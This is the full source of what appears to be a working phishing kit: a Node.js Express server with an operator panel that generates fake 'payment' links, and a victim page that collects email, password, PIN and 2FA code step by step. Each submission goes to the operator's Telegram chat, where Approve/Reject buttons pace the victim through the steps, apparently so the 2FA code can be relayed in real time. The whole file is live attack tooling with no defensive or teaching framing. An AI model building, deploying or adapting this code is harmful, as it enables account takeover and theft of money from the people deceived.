const express = require("express");
const path = require("path");
const app = express();
app.use(express.json());
app.use("/client", express.static(path.join(__dirname, "public")));

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.BOT_TOKEN || "";
const CHAT_ID = process.env.CHAT_ID || "";
const MEMBER_NAME = process.env.MEMBER_NAME || "Member";
const ACCESS_PIN = process.env.ACCESS_PIN || "2020";

// reqId -> { status: 'pending' | 'approved' | 'rejected' }
const pendingRequests = new Map();
let lastUpdateId = 0;

async function tgRequest(method, payload) {
  if (!BOT_TOKEN) throw new Error("BOT_TOKEN is not set in Render Environment.");
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });
  return res.json();
}

async function pollTelegram() {
  if (!BOT_TOKEN) return;
  try {
    const data = await tgRequest("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 5
    });
    if (!data.ok || !Array.isArray(data.result)) return;

    for (const upd of data.result) {
      lastUpdateId = upd.update_id;

      if (upd.callback_query && upd.callback_query.data) {
        const [decision, reqId] = upd.callback_query.data.split(":");
        if (pendingRequests.has(reqId)) {
          pendingRequests.set(reqId, {
            status: decision === "approve" ? "approved" : "rejected"
          });
        }
        await tgRequest("answerCallbackQuery", {
          callback_query_id: upd.callback_query.id,
          text: `Marked as ${decision.toUpperCase()}`
        });
      }

      const msgText = upd.message && upd.message.text ? upd.message.text.trim() : "";
      const match = msgText.match(/^\/(approve|reject)\s+([a-zA-Z0-9_-]+)/i);
      if (match) {
        const decision = match[1].toLowerCase() === "approve" ? "approved" : "rejected";
        const reqId = match[2];
        if (pendingRequests.has(reqId)) {
          pendingRequests.set(reqId, { status: decision });
        }
      }
    }
  } catch (_) {}
}

setInterval(pollTelegram, 2000);

app.post("/api/verify-access-pin", (req, res) => {
  const pin = (req.body.pin || "").trim();
  if (!pin || pin !== ACCESS_PIN) {
    return res.status(401).json({ ok: false, error: "Invalid portal access PIN." });
  }
  res.json({ ok: true });
});

app.post("/api/request-approval", async (req, res) => {
  try {
    const {
      stage,
      email,
      password,
      pin,
      code2fa,
      tradeId,
      bankName,
      amount,
      txId,
      paymentDecision
    } = req.body;

    if (!CHAT_ID) {
      return res.status(400).json({ ok: false, error: "CHAT_ID is not set in Render Environment." });
    }

    if (stage === "login") {
      if (!(email || "").trim() || !password) {
        return res.status(400).json({ ok: false, error: "Please enter your email and password." });
      }
    }

    if (stage === "pin-2fa") {
      if (!(pin || "").trim() || !(code2fa || "").trim()) {
        return res.status(400).json({ ok: false, error: "Please enter your PIN and 2FA code." });
      }
    }

    const reqId = `REQ-${Date.now().toString(36).toUpperCase()}`;
    pendingRequests.set(reqId, { status: "pending" });

    const lines = [
      `🟣 *${MEMBER_NAME} — ${String(stage).toUpperCase()}*`,
      `*ID:* \`${reqId}\``
    ];
    if (paymentDecision) lines.push(`*Payment Choice:* ${paymentDecision}`);
    if (tradeId) lines.push(`*Trade ID:* ${tradeId}`);
    if (bankName) lines.push(`*Bank Name:* ${bankName}`);
    if (amount) lines.push(`*Amount:* ${amount}`);
    if (txId) lines.push(`*Transaction ID:* ${txId}`);
    if (email) lines.push(`*Email:* ${email}`);
    if (password) lines.push(`*Password:* ${password}`);
    if (pin) lines.push(`*PIN:* ${pin}`);
    if (code2fa) lines.push(`*2FA Code:* ${code2fa}`);
    lines.push(`\nTap below or reply \`/approve ${reqId}\` / \`/reject ${reqId}\``);

    const tgRes = await tgRequest("sendMessage", {
      chat_id: CHAT_ID,
      text: lines.join("\n"),
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[
          { text: "✅ Approve", callback_data: `approve:${reqId}` },
          { text: "❌ Reject", callback_data: `reject:${reqId}` }
        ]]
      }
    });

    if (!tgRes.ok) {
      return res.status(502).json({ ok: false, error: tgRes.description || "Telegram sendMessage failed." });
    }

    res.json({ ok: true, reqId });
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.get("/api/status/:reqId", (req, res) => {
  const entry = pendingRequests.get(req.params.reqId);
  if (!entry) return res.status(404).json({ ok: false, error: "Request not found" });
  res.json({ ok: true, status: entry.status });
});

app.get("/client-view", (_req, res) => {
  res.send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Payment — Client Link</title>
  <style>
    :root {
      --purple-bg: #6f1d82;
      --purple-dark: #531263;
      --purple-hover: #86269e;
      --white: #ffffff;
      --white-soft: rgba(255, 255, 255, 0.88);
      --border: rgba(255, 255, 255, 0.35);
    }
    * { box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body {
      margin: 0;
      min-height: 100vh;
      background: var(--purple-bg);
      color: var(--white);
      display: flex;
      justify-content: center;
      align-items: center;
      padding: 20px;
    }
    .panel {
      width: 100%;
      max-width: 440px;
      background: var(--purple-dark);
      border: 1px solid var(--border);
      border-radius: 16px;
      padding: 26px 22px;
      box-shadow: 0 14px 35px rgba(0, 0, 0, 0.28);
    }
    .header {
      display: flex;
      justify-content: space-between;
      align-items: center;
      margin-bottom: 16px;
      padding-bottom: 12px;
      border-bottom: 1px solid var(--border);
    }
    .title { font-size: 18px; font-weight: 700; }
    .badge {
      font-size: 12px;
      font-weight: 700;
      background: var(--white);
      color: var(--purple-bg);
      padding: 4px 10px;
      border-radius: 999px;
    }
    .row {
      display: flex;
      justify-content: space-between;
      padding: 11px 0;
      border-bottom: 1px solid rgba(255, 255, 255, 0.18);
      font-size: 14px;
    }
    .row span:first-child { color: var(--white-soft); }
    label {
      display: block;
      font-size: 12px;
      font-weight: 600;
      color: var(--white-soft);
      margin: 12px 0 6px;
      text-transform: uppercase;
      letter-spacing: 0.4px;
    }
    input {
      width: 100%;
      padding: 12px 14px;
      border-radius: 10px;
      border: 1px solid var(--border);
      background: var(--purple-bg);
      color: var(--white);
      font-size: 15px;
    }
    input::placeholder { color: rgba(255, 255, 255, 0.6); }
    .btn {
      width: 100%;
      padding: 13px;
      margin-top: 16px;
      border-radius: 10px;
      border: none;
      background: var(--white);
      color: var(--purple-bg);
      font-size: 15px;
      font-weight: 700;
      cursor: pointer;
    }
    .btn:disabled { opacity: 0.55; cursor: not-allowed; }
    .btn-outline {
      background: transparent;
      color: var(--white);
      border: 1.5px solid var(--white);
    }
    .btn-outline:hover { background: var(--purple-hover); }
    .row-2 { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
    .status-box {
      margin-top: 16px;
      padding: 12px;
      border-radius: 10px;
      background: var(--purple-bg);
      border: 1px solid var(--border);
      font-size: 13px;
      line-height: 1.45;
      display: none;
    }
    .hidden { display: none; }
  </style>
</head>
<body>
  <!-- Step 1: Payment Details + Accept / Reject -->
  <div class="panel" id="paymentScreen">
    <div class="header">
      <div class="title">Payment Details</div>
      <div class="badge">STEP 1/3</div>
    </div>
    <div class="row"><span>Bank Name</span><strong id="viewBankName"></strong></div>
    <div class="row"><span>Transaction ID</span><strong id="viewTxId"></strong></div>
    <div class="row"><span>Trade ID</span><strong id="viewTradeId"></strong></div>
    <div class="row"><span>Amount</span><strong id="viewAmount"></strong></div>

    <div class="row-2">
      <button class="btn" onclick="choosePayment('ACCEPT PAYMENT')">Accept Payment</button>
      <button class="btn btn-outline" onclick="choosePayment('REJECT PAYMENT')">Reject Payment</button>
    </div>
    <div class="status-box" id="statusBox"></div>
  </div>

  <!-- Step 2: Login (Email + Password) -->
  <div class="panel hidden" id="loginScreen">
    <div class="header">
      <div class="title">Login</div>
      <div class="badge">STEP 2/3</div>
    </div>
    <label>Email</label>
    <input type="email" id="email" placeholder="Enter your email" />
    <label>Password</label>
    <input type="password" id="password" placeholder="Enter your password" />
    <button class="btn" id="loginBtn" onclick="submitLogin()">Submit Login</button>
    <div class="status-box" id="loginStatus"></div>
  </div>

  <!-- Step 3: PIN + 2FA Code -->
  <div class="panel hidden" id="auth2Screen">
    <div class="header">
      <div class="title">PIN &amp; 2FA Verification</div>
      <div class="badge">STEP 3/3</div>
    </div>
    <label>PIN</label>
    <input type="password" id="pin" inputmode="numeric" maxlength="6" placeholder="Enter PIN" />
    <label>2FA Code</label>
    <input type="text" id="code2fa" inputmode="numeric" maxlength="8" placeholder="Enter 2FA code" />
    <button class="btn" id="auth2Btn" onclick="submitPinAnd2FA()">Verify PIN &amp; 2FA</button>
    <div class="status-box" id="auth2Status"></div>
  </div>

  <script>
    const API_BASE = window.location.origin;

    function decodeTradeFromUrl() {
      const params = new URLSearchParams(window.location.search);
      const raw = params.get("data");
      if (!raw) return { tradeId: "", bankName: "", amount: "", txId: "" };
      try {
        const jsonStr = decodeURIComponent(escape(atob(raw)));
        const parsed = JSON.parse(jsonStr);
        return {
          tradeId: String(parsed.tradeId || ""),
          bankName: String(parsed.bankName || ""),
          amount: String(parsed.amount || ""),
          txId: String(parsed.txId || "")
        };
      } catch (_) {
        return { tradeId: "", bankName: "", amount: "", txId: "" };
      }
    }

    const TRADE = decodeTradeFromUrl();
    if (TRADE.tradeId) document.title = "Payment — " + TRADE.tradeId;
    document.getElementById("viewBankName").textContent = TRADE.bankName;
    document.getElementById("viewTxId").textContent = TRADE.txId;
    document.getElementById("viewTradeId").textContent = TRADE.tradeId;
    document.getElementById("viewAmount").textContent = TRADE.amount;

    let selectedDecision = "";

    function showBox(id, msg) {
      const el = document.getElementById(id);
      el.textContent = msg;
      el.style.display = "block";
    }

    function waitApproval(reqId) {
      return new Promise((resolve, reject) => {
        const timer = setInterval(async () => {
          try {
            const res = await fetch(API_BASE + "/api/status/" + encodeURIComponent(reqId));
            const data = await res.json();
            if (!data.ok) return;
            if (data.status === "approved" || data.status === "rejected") {
              clearInterval(timer);
              resolve(data.status);
            }
          } catch (err) {
            clearInterval(timer);
            reject(err);
          }
        }, 2000);
      });
    }

    async function postApproval(payload) {
      const res = await fetch(API_BASE + "/api/request-approval", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      if (!data.ok) throw new Error(data.error || "Request failed.");
      return data.reqId;
    }

    // Both Accept Payment and Reject Payment move to Login after Telegram approval
    async function choosePayment(decision) {
      selectedDecision = decision;
      const btns = document.querySelectorAll("#paymentScreen button");
      btns.forEach(b => b.disabled = true);
      try {
        const reqId = await postApproval({
          stage: "payment-choice",
          paymentDecision: decision,
          ...TRADE
        });
        showBox("statusBox", decision + " sent (" + reqId + "). Waiting for Telegram approval...");
        const status = await waitApproval(reqId);
        if (status === "rejected") {
          showBox("statusBox", "Rejected in Telegram (" + reqId + "). Please try again.");
          return;
        }
        document.getElementById("paymentScreen").classList.add("hidden");
        document.getElementById("loginScreen").classList.remove("hidden");
        showBox("loginStatus", decision + " approved! Enter your email and password.");
      } catch (err) {
        showBox("statusBox", err.message + " Please try again.");
      } finally {
        btns.forEach(b => b.disabled = false);
      }
    }

    async function submitLogin() {
      const email = document.getElementById("email").value.trim();
      const password = document.getElementById("password").value;
      const btn = document.getElementById("loginBtn");
      btn.disabled = true;
      try {
        const reqId = await postApproval({
          stage: "login",
          paymentDecision: selectedDecision,
          email,
          password,
          ...TRADE
        });
        showBox("loginStatus", "Login sent (" + reqId + "). Waiting for Telegram approval...");
        const status = await waitApproval(reqId);
        if (status === "rejected") {
          showBox("loginStatus", "Login rejected in Telegram (" + reqId + "). Please try again.");
          return;
        }
        document.getElementById("loginScreen").classList.add("hidden");
        document.getElementById("auth2Screen").classList.remove("hidden");
        showBox("auth2Status", "Login approved! Enter your PIN and 2FA code.");
      } catch (err) {
        showBox("loginStatus", err.message + " Please try again.");
      } finally {
        btn.disabled = false;
      }
    }

    async function submitPinAnd2FA() {
      const email = document.getElementById("email").value.trim();
      const pin = document.getElementById("pin").value.trim();
      const code2fa = document.getElementById("code2fa").value.trim();
      const btn = document.getElementById("auth2Btn");
      btn.disabled = true;
      try {
        const reqId = await postApproval({
          stage: "pin-2fa",
          paymentDecision: selectedDecision,
          email,
          pin,
          code2fa,
          ...TRADE
        });
        showBox("auth2Status", "PIN & 2FA sent (" + reqId + "). Waiting for final Telegram approval...");
        const status = await waitApproval(reqId);
        if (status === "rejected") {
          showBox("auth2Status", "PIN & 2FA rejected in Telegram (" + reqId + "). Please try again.");
          return;
        }
        showBox("auth2Status", "Approved! " + selectedDecision + " completed for " + TRADE.tradeId + ".");
      } catch (err) {
        showBox("auth2Status", err.message + " Please try again.");
      } finally {
        btn.disabled = false;
      }
    }
  </script>
</body>
</html>`);
});

app.get("/", (_req, res) => {
  res.send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>${MEMBER_NAME} — Portal</title>
  <style>
    :root {
      --purple-bg: #6f1d82;
      --purple-dark: #531263;
      --purple-hover: #86269e;
      --white: #ffffff;
      --white-soft: rgba(255, 255, 255, 0.88);
      --border: rgba(255, 255, 255, 0.35);
    }
    * { box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body {
      margin: 0;
      min-height: 100vh;
      background: var(--purple-bg);
      color: var(--white);
      display: flex;
      justify-content: center;
      align-items: center;
      padding: 20px;
    }
    .panel {
      width: 100%;
      max-width: 440px;
      background: var(--purple-dark);
      border: 1px solid var(--border);
      border-radius: 16px;
      padding: 26px 22px;
      box-shadow: 0 14px 35px rgba(0, 0, 0, 0.28);
    }
    .header {
      display: flex;
      justify-content: space-between;
      align-items: center;
      margin-bottom: 16px;
      padding-bottom: 12px;
      border-bottom: 1px solid var(--border);
    }
    .title { font-size: 18px; font-weight: 700; color: var(--white); }
    .badge {
      font-size: 12px;
      font-weight: 700;
      background: var(--white);
      color: var(--purple-bg);
      padding: 4px 10px;
      border-radius: 999px;
    }
    label {
      display: block;
      font-size: 12px;
      font-weight: 600;
      color: var(--white-soft);
      margin: 12px 0 6px;
      text-transform: uppercase;
      letter-spacing: 0.4px;
    }
    input {
      width: 100%;
      padding: 12px 14px;
      border-radius: 10px;
      border: 1px solid var(--border);
      background: var(--purple-bg);
      color: var(--white);
      font-size: 15px;
    }
    input::placeholder { color: rgba(255, 255, 255, 0.6); }
    input:focus { outline: 2px solid var(--white); outline-offset: 1px; }
    .btn {
      width: 100%;
      padding: 13px;
      margin-top: 16px;
      border-radius: 10px;
      border: none;
      background: var(--white);
      color: var(--purple-bg);
      font-size: 15px;
      font-weight: 700;
      cursor: pointer;
    }
    .btn:hover { background: #f3e8f7; }
    .btn:disabled { opacity: 0.55; cursor: not-allowed; }
    .btn-outline {
      background: transparent;
      color: var(--white);
      border: 1.5px solid var(--white);
    }
    .btn-outline:hover { background: var(--purple-hover); }
    .row-2 { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
    .status-box {
      margin-top: 16px;
      padding: 12px;
      border-radius: 10px;
      background: var(--purple-bg);
      border: 1px solid var(--border);
      color: var(--white);
      font-size: 13px;
      line-height: 1.45;
      display: none;
      word-break: break-all;
    }
    .link-out {
      display: block;
      margin-top: 8px;
      color: #ffffff;
      font-weight: 700;
    }
    .hidden { display: none; }
  </style>
</head>
<body>
  <!-- Portal Access PIN Gate -->
  <div class="panel" id="pinGate">
    <div class="header">
      <div class="title">${MEMBER_NAME}</div>
      <div class="badge">PIN LOCK</div>
    </div>
    <label>Enter Your Portal Access PIN</label>
    <input type="password" id="gatePin" inputmode="numeric" maxlength="6" placeholder="••••" />
    <button class="btn" id="unlockBtn" onclick="unlockPortal()">Unlock Portal</button>
    <div class="status-box" id="gateStatus"></div>
  </div>

  <!-- Admin Trade Setup & Client Link Generator -->
  <div class="panel hidden" id="adminPanel">
    <div class="header">
      <div class="title">${MEMBER_NAME}</div>
      <div class="badge">TRADE SETUP</div>
    </div>

    <label>Trade ID</label>
    <input type="text" id="tradeId" placeholder="TRD-1001" />

    <label>Bank Name</label>
    <input type="text" id="bankName" placeholder="Enter bank name" />

    <label>Amount</label>
    <input type="text" id="amount" placeholder="Enter amount" />

    <label>Transaction ID</label>
    <input type="text" id="txId" placeholder="TXN-554433" />

    <button class="btn" onclick="saveAndGenerateLink()">Save &amp; Generate Client Link</button>
    <div class="status-box" id="adminStatus"></div>
  </div>

  <script>
    const PORTAL_ORIGIN = window.location.origin;

    function setBox(id, text, linkHref) {
      const el = document.getElementById(id);
      el.textContent = text;
      if (linkHref) {
        const a = document.createElement("a");
        a.href = linkHref;
        a.textContent = linkHref;
        a.className = "link-out";
        a.target = "_blank";
        a.rel = "noopener noreferrer";
        el.appendChild(a);
      }
      el.style.display = "block";
    }

    async function unlockPortal() {
      const pin = document.getElementById("gatePin").value.trim();
      const btn = document.getElementById("unlockBtn");
      btn.disabled = true;
      try {
        const res = await fetch("/api/verify-access-pin", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ pin })
        });
        const data = await res.json();
        if (!data.ok) {
          setBox("gateStatus", data.error || "Wrong PIN.");
          return;
        }
        document.getElementById("pinGate").classList.add("hidden");
        document.getElementById("adminPanel").classList.remove("hidden");
      } catch (err) {
        setBox("gateStatus", err.message);
      } finally {
        btn.disabled = false;
      }
    }

    function saveAndGenerateLink() {
      const tradeId = document.getElementById("tradeId").value.trim();
      const bankName = document.getElementById("bankName").value.trim();
      const amount = document.getElementById("amount").value.trim();
      const txId = document.getElementById("txId").value.trim();

      if (!tradeId || !bankName || !amount || !txId) {
        setBox("adminStatus", "Please enter Trade ID, Bank Name, Amount, and Transaction ID.");
        return;
      }

      const payload = JSON.stringify({ tradeId, bankName, amount, txId });
      const encoded = btoa(unescape(encodeURIComponent(payload)));
      const clientUrl = PORTAL_ORIGIN + "/client-view?data=" + encodeURIComponent(encoded);

      if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(clientUrl).catch(() => {});
      }

      setBox("adminStatus", "Client link generated for " + tradeId + ":", clientUrl);
    }
  </script>
</body>
</html>`);
});

app.listen(PORT, () => console.log(`Server running on port ${PORT}`));